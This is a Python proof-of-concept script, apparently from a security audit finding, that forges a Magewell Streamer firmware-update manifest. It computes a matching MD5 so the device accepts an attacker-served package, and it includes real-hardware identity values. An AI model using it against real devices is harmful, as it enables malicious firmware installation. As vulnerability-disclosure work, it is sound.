#!/usr/bin/env python3
"""Build the JSON that sbox (us_upgrade_module::on_http_req_completed) expects at
GET http://upgrade.magewell.net/upgrade/Class/Firmware/Streamer10.json

Keys recovered from sbox (VA): UpdatePolicy 0x364c3c, Req 0x35780c, Class 0x364c4c,
ProductID 0x364c54, FirmwareID 0x364c68, HardwareVersion 0x364c74, FirmwareVersion 0x364cc8,
Mode 0x356dfc ("Upgrade"/"Downgrade" 0x364efc/0x364cd8), Res 0x364cf0, Property 0x364cf4,
SizeByte 0x364d00, BuildDate 0x364d0c, Package 0x364d18, MD5 0x364d20, ChangeLog 0x364d24.

Usage: mkmanifest.py --package <served .mwf> --url-path /upgrade/Class/Firmware/x.mwf
                     [--product-id 0] [--firmware-id 0] [--hw "\\u0000"] [--version 1.5.999]
                     [--policy-version 1.5] [--md5 <override>] [--out file]
--product-id/--firmware-id/--hw are what the device compares with its own identity (read from the
flash header): the emulated device has no flash, so they are all zero there; on real hardware use
the real values (PRODUCT_ID=0x301 -> "769", HARDWARE_VERSION "E").
"""
import argparse
import hashlib
import json
import pathlib

ap = argparse.ArgumentParser()
ap.add_argument("--package", required=True)
ap.add_argument("--url-path", required=True)
ap.add_argument("--product-id", default="0")
ap.add_argument("--firmware-id", default="0")
ap.add_argument("--hw", default="\\u0000")
ap.add_argument("--version", default="1.5.999")
ap.add_argument("--policy-version", default="1.5")
ap.add_argument("--md5", default=None, help="override the MD5 (to demonstrate the rejection case)")
ap.add_argument("--mode", default="Upgrade")
ap.add_argument("--changelog", default="B04-25 PoC: attacker-controlled package")
ap.add_argument("--out", default="-")
a = ap.parse_args()

data = pathlib.Path(a.package).read_bytes()
md5 = a.md5 or hashlib.md5(data).hexdigest()
doc = {
    "UpdatePolicy": [{
        "Req": {"Class": "Firmware", "ProductID": a.product_id, "FirmwareID": a.firmware_id,
                "HardwareVersion": json.loads('"%s"' % a.hw), "FirmwareVersion": a.policy_version},
        "Mode": a.mode,
    }],
    "Res": [{
        "Property": "0", "SizeByte": len(data), "BuildDate": "2026-12-29",
        "FirmwareVersion": a.version, "Package": a.url_path, "MD5": md5, "ChangeLog": a.changelog,
    }],
}
text = json.dumps(doc)
if a.out == "-":
    print(text)
else:
    pathlib.Path(a.out).write_text(text + "\n")
    print("manifest %s bytes, package %s bytes md5=%s -> %s" % (len(text), len(data), md5, a.out), file=__import__("sys").stderr)
